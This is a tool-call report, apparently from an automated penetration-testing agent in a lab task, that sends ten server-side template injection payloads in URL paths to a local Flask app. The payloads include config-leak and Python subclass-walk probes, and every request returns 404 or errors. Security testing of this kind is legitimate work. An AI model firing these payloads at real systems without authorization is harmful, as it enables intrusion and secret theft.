# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-2-2
- **Identifier**: ssti_receipt_path_probe
- **Call ID**: 3EKpKJ68zQJoC81C0fUH5cBPXKc

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32782
concurrent: 5
delay-seconds: 0
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxMDAzMn0.ahet3A.8OtDxQb7Q2JZcm7yaeotD7qCeG8'
https: auto
max-body-size: 8192
method: GET
paths: |-
    /order/{{7*7}}/receipt
    /order/${7*7}/receipt
    /order/#{7*7}/receipt
    /order/<%=7*7%>/receipt
    /order/{{7*'7'}}/receipt
    /order/${7*'7'}/receipt
    /order/*{7*7}/receipt
    /order/{{config}}/receipt
    /order/{{self.__class__.__mro__}}/receipt
    /order/{{''.__class__.__mro__[1].__subclasses__()}}/receipt
redirect-times: 0
timeout: 10
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 10
[info] Concurrency: 5, Delay: 0.00s, Timeout: 10s
[info] Starting concurrent batch requests...
[error] Request #4 failed to build request for '/order/<%=7*7%>/receipt': parse "http://127.0.0.1:32782/order/<%=7*7%>/receipt": invalid URL escape "%=7"
[info] [5/10] /order/{{7*'7'}}/receipt -> Status: 404, Size: 207 bytes
[info] [3/10] /order/#{7*7}/receipt -> Status: 404, Size: 207 bytes
[info] [2/10] /order/${7*7}/receipt -> Status: 404, Size: 207 bytes
[info] [6/10] /order/${7*'7'}/receipt -> Status: 404, Size: 207 bytes
[info] [1/10] /order/{{7*7}}/receipt -> Status: 404, Size: 207 bytes
[info] [7/10] /order/*{7*7}/receipt -> Status: 404, Size: 207 bytes
[info] [8/10] /order/{{config}}/receipt -> Status: 404, Size: 207 bytes
[info] [9/10] /order/{{self.__class__.__mro__}}/receipt -> Status: 404, Size: 207 bytes
[info] [10/10] /order/{{''.__class__.__mro__[1].__subclasses__()}}/receipt -> Status: 404, Size: 207 bytes
[info] === Batch Request Summary ===
[info] Total: 10, Success: 9, Filtered: 0, Errors: 1
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-397707271.txt
[info] === Batch HTTP Request Results ===
Total Requests: 10
Successful: 9
Filtered: 0
Errors: 1

--- Request #4 [ERROR] ---
Path: /order/<%=7*7%>/receipt
Error: parse "http://127.0.0.1:32782/order/<%=7*7%>/receipt": invalid URL escape "%=7"

--- Request #5 ---
Path: /order/{{7*'7'}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #3 ---
Path: /order/#{7*7}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #2 ---
Path: /order/${7*7}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #6 ---
Path: /order/${7*'7'}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #1 ---
Path: /order/{{7*7}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #7 ---
Path: /order/*{7*7}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #8 ---
Path: /order/{{config}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #9 ---
Path: /order/{{self.__class__.__mro__}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>


--- Request #10 ---
Path: /order/{{''.__class__.__mro__[1].__subclasses__()}}/receipt
Status: 404
Size: 207 bytes
HTTPS: false
Response:
HTTP/1.1 404 NOT FOUND
Server: Werkzeug/3.1.8 Python/3.9.25
Date: Thu, 28 May 2026 02:57:29 GMT
Content-Type: text/html; charset=utf-8
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Connection: close
Content-Length: 207

<!doctype html>
<html lang=en>
<title>404 Not Found</title>
<h1>Not Found</h1>
<p>The requested URL was not found on the server. If you entered the URL manually please check your spelling and try again.</p>



[info] 
=== Results Summary Table ===
[info] Index  Path                                               Status   Size      
[info] ----------------------------------------------------------------------
[info] 4      /order/<%=7*7%>/receipt                            ERROR    -         
[info] 5      /order/{{7*'7'}}/receipt                           404      207       
[info] 3      /order/#{7*7}/receipt                              404      207       
[info] 2      /order/${7*7}/receipt                              404      207       
[info] 6      /order/${7*'7'}/receipt                            404      207       
[info] 1      /order/{{7*7}}/receipt                             404      207       
[info] 7      /order/*{7*7}/receipt                              404      207       
[info] 8      /order/{{config}}/receipt                          404      207       
[info] 9      /order/{{self.__class__.__mro__}}/receipt          404      207       
[info] 10     /order/{{''.__class__.__mro__[1].__subclasses...   404      207       
[info] 
=== Batch HTTP Request Complete ===
``````````

## STDERR

(empty)
